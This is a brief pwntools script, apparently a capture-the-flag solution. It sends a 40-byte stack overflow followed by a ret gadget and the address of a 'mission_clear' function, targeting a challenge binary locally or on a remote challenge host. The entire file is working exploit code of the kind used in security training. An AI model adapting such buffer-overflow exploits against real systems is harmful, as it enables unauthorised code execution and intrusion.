from pwn import *
context.arch='amd64'; context.log_level='error'
exe='./samus_stack_smash'
elf=ELF(exe,checksec=False)
WIN=elf.sym['mission_clear']          # 0x401216
RET=next(elf.search(asm('ret'),executable=True))
def go(io):
    io.recvuntil(b'glyphs:', timeout=5)
    io.sendline(b'A'*40 + p64(RET) + p64(WIN))
    print(io.recvall(timeout=6).decode(errors='replace'))
io = remote('159.89.224.241',1337) if args.REMOTE else process(exe)
go(io)
